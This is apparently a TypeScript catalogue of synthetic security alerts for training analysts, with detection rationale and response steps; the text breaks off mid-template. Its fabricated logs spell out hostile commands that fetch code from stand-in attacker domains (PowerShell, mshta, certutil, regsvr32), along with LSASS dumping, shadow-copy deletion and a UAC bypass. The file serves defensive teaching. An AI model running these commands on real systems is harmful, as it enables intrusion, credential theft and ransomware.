// ============================================================
// v60.1 P1B.2 — CATALOGUE BATCH 2: Endpoint + Network & Web
// (32 attack templates + 18 noise templates = 50)
// Quote convention: single-quoted fields contain NO apostrophes;
// template literals ONLY where interpolation is needed.
// ============================================================
import type { AlertTemplate, AlertContent } from './templates'
import { rr, pick, hex, logTs, intHost, intUser, wsHost, extPick, intIp, domPick, enrichmentFor } from './catalogue-v601-helpers'
import type { ChainContext } from './ids'

const eport = () => rr(40000, 65000)

function mk(
  key: string, type: string, source: string, severity: AlertContent['severity'], weight: number,
  gen: (ctx?: ChainContext) => AlertContent,
): AlertTemplate {
  return { key, type, source, severity, weight, gen }
}

export const BATCH2_TEMPLATES: AlertTemplate[] = [
  // ---------------- ENDPOINT — ATTACK ----------------
  mk('edr-encoded-powershell', 'Execution', 'EDR', 'High', 7, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    const attackerDomain = domPick(ctx)
    const eventCount = rr(300,2000)
    return {
    type: 'Execution', source: 'EDR', severity: 'High',
    title: 'Encoded PowerShell command executed on endpoint',
    description: `powershell.exe spawned by ${pick(['winword.exe', 'excel.exe', 'outlook.exe'])} on ${victimHost} with -EncodedCommand (${eventCount} bytes base64). Decoded: downloads a payload from ${attackerDomain} and executes it in memory. Office applications do not legitimately script encoded PowerShell.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(5)}","host":"${victimHost}","proc":"powershell.exe","parent":"${pick(['winword.exe', 'excel.exe'])}","cmdline":"-nop -w hidden -enc ${hex(48)}...","encoded_len":${eventCount},"decoded_intent":"IEX DownloadString hxxps://${attackerDomain}/a.ps1","network":"${extIp}:443","amsi":"bypass attempted"}`,
    mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
    groundTruth: 'True Positive',
    triageGuide: 'Office-parented encoded PowerShell is document-triggered execution — the machine is compromised at the moment of the event. Isolate, pull the decoded command, and hunt the download URL and hash estate-wide.',
    why: 'Encoding exists to evade review: no legitimate admin workflow base64-obfuscates PowerShell inside an Office process. The decode reveals the intent, but the shape alone justifies containment.',
    actions: ['Network-isolate the host immediately', 'Decode the command and block the URL/hash', 'Hunt the parent document and its mail origin', 'Reimage: in-memory execution means unknown dwell time'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-rundll32-abuse', 'Execution', 'EDR', 'High', 6, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    const victimUser = intUser(ctx)
    return {
    type: 'Execution', source: 'EDR', severity: 'High',
    title: 'rundll32 executing from a user-writable path with an ordinal call',
    description: `rundll32.exe on ${victimHost} loaded a DLL from the user Roaming profile and invoked an ordinal export. rundll32 in a user directory calling ordinals is LOLBin abuse — proxy execution of a malicious DLL.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: victimUser,
    rawLog: `{"ts":"${logTs(6)}","host":"${victimHost}","proc":"rundll32.exe","cmdline":"rundll32.exe C:\\\\Users\\\\${victimUser}\\\\AppData\\\\Roaming\\\\update.dll,#${rr(1, 9)}","path_context":"user-writable","signature":"unsigned","parent":"explorer.exe","egress":"${extIp}:443"}`,
    mitreId: 'T1218.011', mitreName: 'System Binary Proxy Execution: Rundll32', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'rundll32 from user-writable paths is not normal Windows behavior — the DLL is the payload. Quarantine the file, detonate in the sandbox, and trace what wrote it.',
    why: 'LOLBins like rundll32 are trusted binaries attackers rent for execution: the process is legitimate, the DLL it loads is not. User-writable path plus ordinal call plus unsigned DLL is the full malicious shape.',
    actions: ['Quarantine the DLL and submit to sandbox', 'Identify the process that wrote the DLL', 'Block the egress IP; hunt the hash estate-wide', 'Isolate the host if the parent chain shows injection'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-mshta-exec', 'Execution', 'EDR', 'High', 5, (ctx) => {
    const victimHost = wsHost(ctx)
    const attackerDomain = domPick(ctx)
    return {
    type: 'Execution', source: 'EDR', severity: 'High',
    title: 'mshta retrieving and executing a remote scriptlet',
    description: `mshta.exe executed on ${victimHost} with a URL argument pointing at ${attackerDomain} — the remote application payload (scriptlet) runs JScript that drops and runs a loader. mshta with remote content is essentially never legitimate.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 80, protocol: 'HTTP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(7)}","host":"${victimHost}","proc":"mshta.exe","cmdline":"mshta.exe http://${attackerDomain}/update.hta","retrieved_sha256":"${hex(64)}","script_engine":"JScript","child":"cmd.exe","parent":"winword.exe"}`,
    mitreId: 'T1218.005', mitreName: 'System Binary Proxy Execution: Mshta', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'mshta plus a remote URL is document-to-code execution in one step. Kill the process tree, block the domain, and treat the host as compromised — the HTA ran with user privileges.',
    why: 'mshta is the classic HTML-application LOLBin: it turns a URL into executed script, bypassing script-file blocking. Its legitimate uses never involve remote fetches.',
    actions: ['Kill the mshta process tree; block the domain', 'Hunt the loader the scriptlet dropped', 'Trace the parent document (mail or download)', 'Isolate the host for triage'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-certutil-download', 'Execution', 'EDR', 'Medium', 5, (ctx) => {
    const victimHost = wsHost(ctx)
    const attackerDomain = domPick(ctx)
    const hitCount = rr(300,900)
    return {
    type: 'Execution', source: 'EDR', severity: 'Medium',
    title: 'certutil used to download a file (not a certificate)',
    description: `certutil.exe -urlcache -split -f fetching an executable disguised as a PNG from ${attackerDomain} on ${victimHost} — the certificate tool downloading ${hitCount} KB of executable. Attackers abuse certutil as a signed downloader.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(8)}","host":"${victimHost}","proc":"certutil.exe","cmdline":"certutil -urlcache -split -f https://${attackerDomain}/svchost.png","output":"svchost.png (${hitCount}KB)","magic":"PE executable","signed_tool":true,"subsequent_load":false}`,
    mitreId: 'T1105', mitreName: 'Ingress Tool Transfer', mitreTactic: 'Command and Control',
    groundTruth: 'True Positive',
    triageGuide: 'certutil downloading non-certificate content is staging. The file has not executed yet — there is a narrow window: delete the file, block the domain, and find the process that orchestrated the download.',
    why: 'Signed Windows binaries like certutil make reliable downloaders that application allowlists trust. The -urlcache -f pattern is unambiguous: no certificate workflow downloads PE files.',
    actions: ['Delete the staged file; block the source domain', 'Find the orchestrating process (who ran certutil)', 'Monitor for the load attempt — catch it pre-execution', 'Isolate if the parent chain shows compromise'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-regsvr-proxy', 'Execution', 'EDR', 'Medium', 4, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Execution', source: 'EDR', severity: 'Medium',
    title: 'regsvr32 with a remote script (squiblydoo pattern)',
    description: `regsvr32.exe with an /i:http argument on ${victimHost} — the squiblydoo technique: the registration server fetches and executes remote scriptlet content, and regsvr32 exits clean leaving minimal artifacts.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 80, protocol: 'HTTP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(9)}","host":"${victimHost}","proc":"regsvr32.exe","cmdline":"regsvr32 /i:http://${domPick(ctx)}/s.sct scrobj.dll","technique":"squiblydoo","scriptlet_sha256":"${hex(64)}","network_egress":"${extIp}:80","parent":"cmd.exe"}`,
    mitreId: 'T1218.010', mitreName: 'System Binary Proxy Execution: Regsvr32', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'The /i: flag with an http argument is the tell — regsvr32 registering a URL is proxy execution. Block the domain, pull the scriptlet from cache, and check for the follow-on payload.',
    why: 'Squiblydoo exists because regsvr32 is signed, ubiquitous, and can execute remote script with a clean exit — application control sees a trusted binary doing trusted things.',
    actions: ['Block the scriptlet domain', 'Extract the cached scriptlet for analysis', 'Hunt for the follow-on payload hash', 'Review application-control logs for related LOLBin chains'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-wmi-persistence', 'Persistence', 'EDR', 'High', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Persistence', source: 'EDR', severity: 'High',
    title: 'WMI event subscription created for persistence',
    description: `A permanent WMI event subscription appeared on ${victimHost}: an EventFilter triggers on startup and feeds an ActiveScriptEventConsumer that runs a batch file in the Users Public folder. Installed by an elevated process with no deployment ticket — this is boot persistence.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 135, protocol: 'RPC',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(30)}","host":"${victimHost}","event":"wmi_subscription_created","filter":"SysmonUpdate (startup)","consumer":"ActiveScriptEventConsumer","payload":"C:\\\\Users\\\\Public\\\\svc.bat","installed_by":"elevated cmd.exe","deployment_ticket":"none","bat_sha256":"${hex(64)}"}`,
    mitreId: 'T1546.003', mitreName: 'Event Triggered Execution: WMI Event Subscription', mitreTactic: 'Persistence',
    groundTruth: 'True Positive',
    triageGuide: 'Permanent WMI subscriptions survive reboots and user-profile rebuilds — remove the binding, filter, and consumer objects explicitly. The batch file they run names the payload lineage.',
    why: 'WMI persistence is file-light and survives most cleanup: nothing in Run keys or scheduled tasks, just repository objects. No deployment ticket plus a user-writable payload is the malicious signature.',
    actions: ['Remove all three WMI objects (binding, filter, consumer)', 'Analyze the payload batch; hunt its hash', 'Find the elevating process that installed the subscription', 'Audit other hosts for identical filter names'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-runkey-persistence', 'Persistence', 'EDR', 'Medium', 6, (ctx) => {
    const victimHost = wsHost(ctx)
    return {
    type: 'Persistence', source: 'EDR', severity: 'Medium',
    title: 'Run key written by a document-spawned process',
    description: `A HKCU Run value impersonating a sync client was written on ${victimHost} — the writer is powershell.exe whose parent was an Office application. The target binary is unsigned, lives in the user Temp folder, and hashes to a known loader family.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(40)}","host":"${victimHost}","event":"registry_runkey_write","key":"HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run","value":"OneDriveUpdate","data":"C:\\\\Users\\\\...\\\\Temp\\\\odupd.exe","writer":"powershell.exe","writer_parent":"winword.exe","signed":false,"sha256":"${hex(64)}"}`,
    mitreId: 'T1547.001', mitreName: 'Registry Run Keys / Startup Folder', mitreTactic: 'Persistence',
    groundTruth: 'True Positive',
    triageGuide: 'The writer parentage is the verdict: Office to PowerShell writing a Run key is a phishing payload installing itself. Delete the key and the binary, then reimage — the loader already ran.',
    why: 'Run keys are the cheapest user-level persistence, and impersonating sync-client names hides them in plain sight. The writer chain is the discriminator from IT-authored Run keys.',
    actions: ['Delete the Run key and quarantine the binary', 'Treat the host as compromised (loader executed)', 'Hunt the hash and key pattern across workstations', 'Trace the Office parent document'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-lsass-dump', 'Credential Access', 'EDR', 'Critical', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    const count = rr(40,120)
    const tinyCount = rr(0,2)
    return {
    type: 'Credential Access', source: 'EDR', severity: 'Critical',
    title: 'LSASS memory accessed for credential extraction',
    description: `A dumping tool opened lsass.exe with PROCESS_VM_READ on ${victimHost} and read ${count} MB. The dump contains every interactive credential on the host. The attempt followed a UAC bypass by ${tinyCount} minutes.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 49670, protocol: 'RPC',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(4)}","host":"${victimHost}","event":"lsass_memory_read","process":"${pick(['procdump.exe', 'rundll32.exe (comsvcs MiniDump)'])}","access":"PROCESS_VM_READ","bytes_read_mb":${count},"privilege":"SeDebugPrivilege (elevated ${tinyCount} min prior)","target":"lsass.exe","output_file":"${pick(['C:\\\\Users\\\\Public\\\\dmp', '%TEMP%\\\\out.dmp'])}"}`,
    mitreId: 'T1003.001', mitreName: 'OS Credential Dumping: LSASS Memory', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: 'LSASS dumps harvest every logged-in credential including domain admins. Assume total credential compromise of the host users. Isolate, capture the dump file as evidence, then rotate everything those accounts touched.',
    why: 'One successful LSASS read turns a single workstation into domain-wide risk: service accounts, cached logons, and kerberos tickets all live in that process. The SeDebugPrivilege acquisition right before is the primer.',
    actions: ['Isolate the host; preserve the dump as evidence', 'Rotate credentials for every account logged into it', 'Find the elevation path that granted SeDebug', 'Hunt the dumping process hash estate-wide'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-dll-sideloading', 'Defense Evasion', 'EDR', 'High', 5, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    const smallCount = rr(2,9)
    return {
    type: 'Defense Evasion', source: 'EDR', severity: 'High',
    title: 'Signed application loaded a side-loaded DLL',
    description: `A signed application on ${victimHost} loaded version.dll from its own directory — but the DLL is unsigned, ${smallCount} hours old, and the application usually loads it from System32. Classic side-loading: trusted EXE plus planted DLL.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(10)}","host":"${victimHost}","event":"dll_load","process":"teams.exe","module":"version.dll","expected_path":"C:\\\\Windows\\\\System32\\\\version.dll","actual_path":"C:\\\\Users\\\\...\\\\AppData\\\\Local\\\\Microsoft\\\\Teams\\\\version.dll","signed":false,"file_age_h":${smallCount},"egress":"${extIp}:443"}`,
    mitreId: 'T1574.002', mitreName: 'Hijack Execution Flow: DLL Side-Loading', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'The EXE is legitimate — the DLL beside it is the implant. Quarantine the planted DLL, check what it beaconed to, and find the delivery (the app folder is usually staged by a prior stager).',
    why: 'Side-loading flips trust: the signed application vouches for the attack. DLL search order means a same-directory module wins over System32, so one planted file rides the app reputation.',
    actions: ['Quarantine the planted DLL; block its C2', 'Hunt the app folder across hosts for the same implant', 'Trace the stager that planted the DLL', 'Reimage: side-loads usually accompany deeper compromise'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-process-injection', 'Defense Evasion', 'EDR', 'Critical', 5, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Defense Evasion', source: 'EDR', severity: 'Critical',
    title: 'Process injection into a trusted Windows process',
    description: `On ${victimHost}, an unsigned process used NtMapViewOfSection to inject into ${pick(['explorer.exe', 'svchost.exe', 'lsass.exe'])}. The target process then beaconed to ${extIp}. Injection hides malicious execution inside a clean binary.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(6)}","host":"${victimHost}","event":"process_injection","source":"update.exe","target":"explorer.exe","api":"NtMapViewOfSection","bytes":${rr(40, 400)},"target_beacon":"${extIp}:443","target_sig":"signed (Microsoft)","source_sig":"unsigned"}`,
    mitreId: 'T1055', mitreName: 'Process Injection', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'Injection means the visible process is lying about who is executing. Contain the SOURCE process (the injector), treat the target as tainted, and pivot on the beacon — the injected thread is hard to clean safely.',
    why: 'Defenders triage by process; injection makes the malicious code wear a legitimate process badge. The unsigned injector into a signed target that then beacons is the canonical pattern.',
    actions: ['Isolate the host — injected processes resist cleanup', 'Capture the injector binary and memory', 'Block the beacon destination; hunt it estate-wide', 'Identify the injection delivery (dropper lineage)'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-uac-bypass-fodhelper', 'Privilege Escalation', 'EDR', 'Medium', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Privilege Escalation', source: 'EDR', severity: 'Medium',
    title: 'UAC bypass via registry hijack (fodhelper pattern)',
    description: `On ${victimHost}, a registry key under the ms-settings class hive was written and fodhelper.exe launched ${rr(1, 4)} seconds later — the classic UAC bypass: fodhelper auto-elevates and executes the hijacked command as admin without a prompt.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 135, protocol: 'RPC',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(12)}","host":"${victimHost}","event":"uac_bypass","pattern":"fodhelper","registry_write":"HKCU\\\\Software\\\\Classes\\\\ms-settings\\\\shell\\\\open\\\\command","elevated_process":"cmd.exe (High integrity)","prompt_shown":false,"gap_to_lsass_access":"often < 60s"}`,
    mitreId: 'T1548.002', mitreName: 'Abuse Elevation Control Mechanism: Bypass UAC', mitreTactic: 'Privilege Escalation',
    groundTruth: 'True Positive',
    triageGuide: 'UAC bypass is usually the bridge between a phished user and LSASS dumping. Check what ran with High integrity in the following minutes — the bypass itself is the preamble, the next event is the goal.',
    why: 'fodhelper trusts a HKCU registry key for its launch target: any user process can plant the key and get auto-elevation. No prompt means no user awareness.',
    actions: ['Remove the hijack key; audit High-integrity processes since', 'Check for LSASS access within the next minutes', 'Hunt the same pattern on other workstations', 'Patch and monitor the bypass primitive'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-shadow-copy-delete', 'Impact', 'EDR', 'Critical', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    const smallCount = rr(3,12)
    const eventCount = rr(200,3000)
    const count = rr(10,60)
    return {
    type: 'Impact', source: 'EDR', severity: 'Critical',
    title: 'Volume shadow copies deleted (ransomware preparation)',
    description: `vssadmin delete shadows /all on ${victimHost} removed ${smallCount} restore points. Combined with ${eventCount} file-modification events per second starting ${count} seconds later, this is the pre-encryption step of a ransomware run — recovery options are being destroyed first.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(3)}","host":"${victimHost}","event":"shadow_copy_delete","tool":"vssadmin.exe","shadows_removed":${smallCount},"integrity":"elevated","file_mod_rate_after":"${eventCount}/s at +${count}s","backup_agent":"paused (tampered)"}`,
    mitreId: 'T1490', mitreName: 'Inhibit System Recovery', mitreTactic: 'Impact',
    groundTruth: 'True Positive',
    triageGuide: 'Shadow deletion plus mass file writes equals ransomware live. Isolate NOW (network, not shutdown — memory holds keys sometimes), alert the backup team to verify immutability, and treat every share this host touches as at risk.',
    why: 'Deleting shadows is the tell that separates ransomware from every other mass-write event: the attacker is specifically destroying the recovery path before locking files. The paused backup agent confirms intent.',
    actions: ['Network-isolate immediately; do NOT power off', 'Verify offline and immutable backups NOW', 'Capture memory before the encryption finishes', 'Enumerate shares the host can reach and protect them'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-edr-tamper', 'Defense Evasion', 'SIEM', 'Critical', 5, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    const smallCount = rr(5,30)
    return {
    type: 'Defense Evasion', source: 'SIEM', severity: 'Critical',
    title: 'Endpoint agent tampered with (config unload attempted)',
    description: `On ${victimHost}, reg.exe restored the EDR service registry to a driver-disabling configuration and the agent heartbeat stopped ${smallCount} seconds later. The tamper chain came from an elevated cmd.exe spawned by the same unsigned binary seen in the injection alert lineage.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(2)}","host":"${victimHost}","event":"edr_tamper","action":"service config restore (driver start=disabled)","tool":"reg.exe","elevated":true,"agent_heartbeat":"lost +${smallCount}s","tamper_protection":"blocked process kill, config change succeeded","forensic_buffer":"last 120s uploaded"}`,
    mitreId: 'T1562.001', mitreName: 'Impair Defenses: Disable or Modify Tools', mitreTactic: 'Defense Impairment',
    groundTruth: 'True Positive',
    triageGuide: 'EDR tampering means the attacker had admin and knew the agent stack. The uploaded forensic buffer (pre-blackout) is your evidence — work from it and the SIEM side. Reimage this host; do not trust remote remediation on it.',
    why: 'Going after the agent is a declaration of capability: administration-level access plus platform knowledge. The blackout window is the intrusion window — everything after the heartbeat loss is invisible from the endpoint.',
    actions: ['Pull the pre-blackout forensic buffer; treat as evidence', 'Reimage — do not attempt in-place cleanup', 'Check every host running the same agent version', 'Hunt the tampering binary estate-wide'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-unsigned-driver', 'Defense Evasion', 'EDR', 'High', 4, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Defense Evasion', source: 'EDR', severity: 'High',
    title: 'Vulnerable signed driver loaded (BYOVD pattern)',
    description: `A known-vulnerable signed driver loaded into the kernel on ${victimHost} and issued physical-memory read/write. Bring-your-own-vulnerable-driver: kernel access without a kernel exploit.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(5)}","host":"${victimHost}","event":"driver_load","driver":"${pick(['dbutil', 'gdrv'])}.sys","signature":"revoked (vulnerable, abusable)","source":"C:\\\\Users\\\\Public\\\\","kernel_rw":"true","subsequent":"EDR tamper attempts (blocked)","known_abuse":"CVE in driver allows arbitrary kernel calls"}`,
    mitreId: 'T1068', mitreName: 'Exploitation for Privilege Escalation', mitreTactic: 'Privilege Escalation',
    groundTruth: 'True Positive',
    triageGuide: 'BYOVD gives kernel rights — every user-mode defense is bypassable afterwards. The load itself is the containment trigger: isolate the host and plan reimage; also block the driver hash across the estate.',
    why: 'Vulnerable signed drivers are a permanent kernel door: attackers ship a legitimate vendor driver with a known flaw and call its vulnerable IOCTLs. Kernel read/write makes the OS itself untrustworthy.',
    actions: ['Isolate; plan reimage — kernel compromise persists', 'Block the driver hash estate-wide', 'Enable the vendor vulnerable-driver blocklist', 'Hunt for the user-mode orchestrator'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-office-script-child', 'Execution', 'EDR', 'High', 6, (ctx) => {
    const victimHost = wsHost(ctx)
    const attackerDomain = domPick(ctx)
    return {
    type: 'Execution', source: 'EDR', severity: 'High',
    title: 'Office application spawned a script interpreter',
    description: `An Office application on ${victimHost} spawned a script interpreter directly — no document macro should ever do this. The script ran a downloader that pulled an executable from ${attackerDomain}.`,
    srcIP: intIp(ctx), dstIP: extPick(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(4)}","host":"${victimHost}","parent":"WINWORD.EXE","child":"wscript.exe","child_cmd":"invoice.js","macro_policy":"blocked scripts? bypassed via WSF","download":"https://${attackerDomain}/${hex(6)}.exe","sha256":"${hex(64)}"}`,
    mitreId: 'T1566.001', mitreName: 'Phishing: Spearphishing Attachment', mitreTactic: 'Initial Access',
    groundTruth: 'True Positive',
    triageGuide: 'Office to script interpreter is the highest-fidelity phishing-detection rule there is. The document is patient zero: capture it, block the download domain, isolate the host.',
    why: 'No legitimate workflow has Word running wscript. The parent-child pair alone identifies document-triggered malware — everything downstream follows from this pivot.',
    actions: ['Isolate the host; capture the document', 'Block the download domain and hash', 'Purge the mail that delivered the document', 'Hunt the document hash estate-wide'],
    enrichment: enrichmentFor('phishing'),
    }
  }),
  mk('edr-rmm-abuse', 'Command and Control', 'EDR', 'High', 5, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Command and Control', source: 'EDR', severity: 'High',
    title: 'Unapproved remote-management tool installed and connected',
    description: `An unapproved RMM tool was silently installed on ${victimHost} and connected outbound to a controller. Legitimate RMM use exists — but only through the IT-approved tool and only from the managed install.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(15)}","host":"${victimHost}","event":"rmm_install","tool":"${pick(['ScreenConnect', 'AnyDesk'])}","installer_origin":"user-temp","install_mode":"silent (/quiet /norestart)","approved_tool":"no","controller_id":"${hex(10)}","outbound":"${extIp}:443 established"}`,
    mitreId: 'T1219', mitreName: 'Remote Access Software', mitreTactic: 'Command and Control',
    groundTruth: 'True Positive',
    triageGuide: 'Unapproved RMM means attacker hands on keyboard. Disconnect the host from network, uninstall the tool, and reset the user credentials (the RMM saw everything typed). Then check how it arrived — vishing and malvertising are the usual parents.',
    why: 'Attackers abuse RMM because it is legitimate software on every allowlist: traffic looks like remote support, not C2. The discriminators are the approved tool list and the install path — silent install from user-temp is not IT deployment.',
    actions: ['Isolate; uninstall the RMM and revoke its access tokens', 'Reset the user credentials (keyboard visible to attacker)', 'Trace the arrival vector (call, ad, trojan app)', 'Block the controller endpoint and tool download domains'],
    enrichment: enrichmentFor('malicious'),
    }
  }),
  mk('edr-infostealer', 'Collection', 'EDR', 'Critical', 6, (ctx) => {
    const extIp = extPick(ctx)
    const victimHost = wsHost(ctx)
    const eventCount = rr(1200,9000)
    const smallCount = rr(4,20)
    return {
    type: 'Collection', source: 'EDR', severity: 'Critical',
    title: 'Infostealer behavior: browser credential stores read',
    description: `On ${victimHost}, an unsigned process read browser credential stores, cookie databases, and the crypto-wallet extension folder — ${eventCount} items accessed in ${smallCount} seconds, then a single archive upload to ${extIp}. Stealer families fingerprint the host and sell the output.`,
    srcIP: intIp(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: victimHost, username: intUser(ctx),
    rawLog: `{"ts":"${logTs(6)}","host":"${victimHost}","event":"browser_store_read","process":"${hex(6)}.tmp (unsigned, user-temp)","targets":["Chrome Login Data","Edge Login Data","Local State (DPAPI keys)","Cookies","Wallet extensions"],"items_read":${eventCount},"elapsed_s":${smallCount},"archive_upload":"${extIp} (single POST, ${rr(2, 30)}MB)","browser_masterkey":"decrypted (DPAPI under user)"}`,
    mitreId: 'T1555.003', mitreName: 'Credentials from Password Stores: Credentials from Web Browsers', mitreTactic: 'Credential Access',
    groundTruth: 'True Positive',
    triageGuide: 'Every password and session cookie in those browsers is stolen — the DPAPI key was under the user, so encryption is moot. Force password resets (prioritize corporate SSO), revoke sessions, and check the other devices of the same user.',
    why: 'Infostealers industrialize credential theft: they decrypt browser stores with the user own keys and exfiltrate in seconds. The single-POST archive after a bulk local read is the definitive network signature.',
    actions: ['Reset SSO and stored passwords for the user; revoke all sessions', 'Isolate and reimage (stealers leave grabbers behind)', 'Block the exfil endpoint; search other hosts for the process', 'Check corporate accounts against stealer-log feeds'],
    enrichment: enrichmentFor('malicious'),
    }
  }),

  // ---------------- ENDPOINT — NOISE ----------------
  mk('noise-rmm-admin-script', 'Operations', 'EDR', 'Low', 7, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'IT admin ran a script through the approved RMM',
    description: `A PowerShell remediation script executed on ${victimHost} via the approved RMM — session initiated by the IT service desk, ticket referenced in the script header, internal signature, source the managed tool directory.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: eport(), dstPort: 5985, protocol: 'WinRM',
    hostname: victimHost, username: 'it-svc-rmm',
    rawLog: `{"ts":"${logTs(25)}","host":"${victimHost}","parent":"${pick(['Tanium', 'BeyondTrust'])}-agent.exe","child":"powershell.exe","script":"Fix-PrintSpooler.ps1","signed":"Internal-IT cert","ticket":"SD-${rr(10000, 99999)}","operator":"service-desk","install_dir":"managed","session_log":"RMM console record"}`,
    mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
    groundTruth: 'Benign True Positive',
    triageGuide: 'Verify the three anchors: approved tool (parent process), internal signature, ticket reference. All present — this is the sanctioned twin of the RMM-abuse alert; close citing the ticket.',
    why: 'The script and RMM alert rule exists because the abuse shape is identical; the discriminators are the tool identity, the signer, and the ticket trail — none of which the attacker copies correctly.',
    actions: ['Confirm the parent is the approved RMM', 'Verify the internal signature and ticket', 'Close citing the SD ticket'],
    enrichment: enrichmentFor('clean'),
    }
  }),
  mk('noise-build-lineage', 'Operations', 'EDR', 'Low', 6, (ctx) => {
    const srcIntIp = intIp(ctx)
    const dstIntIp = intIp(ctx)
    const victimHost = wsHost(ctx)
    return {
    type: 'Operations', source: 'EDR', severity: 'Low',
    title: 'Developer build process spawned script children (dev workstation)',
    description: `On ${victimHost} (tagged Engineering), a build pipeline chain executed environment setup scripts. The host is in the developer OU, the repo is internal, the script paths are the project tree, and the pattern recurs at every build.`,
    srcIP: srcIntIp, dstIP: intIp(ctx), srcPort: 0, dstPort: 0, protocol: 'Local',
    hostname: victimHost, username: intUser(ctx),
